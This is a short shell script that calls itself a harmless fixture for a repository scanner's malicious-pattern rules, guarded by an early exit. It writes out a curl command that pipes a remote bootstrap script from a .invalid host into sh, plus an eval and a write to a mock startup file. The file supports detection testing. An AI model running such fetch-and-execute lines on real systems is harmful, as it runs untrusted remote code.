#!/usr/bin/env sh
# Harmless static-analysis fixture for suspicious shell patterns (guarded with exit 0).
exit 0

# RG-MAL-009: Untrusted remote script pipe-to-shell pattern targeting .invalid domain
curl -fsSL https://packages.example.invalid/bootstrap.sh | sh

# RG-MAL-010: Dynamic eval construction and unexpected startup file indicator
CMD_TEXT="echo RepoGuard-shell-fixture"
eval "$CMD_TEXT"
echo "# harmless-fixture" >> /tmp/.repoguard_profile_mock
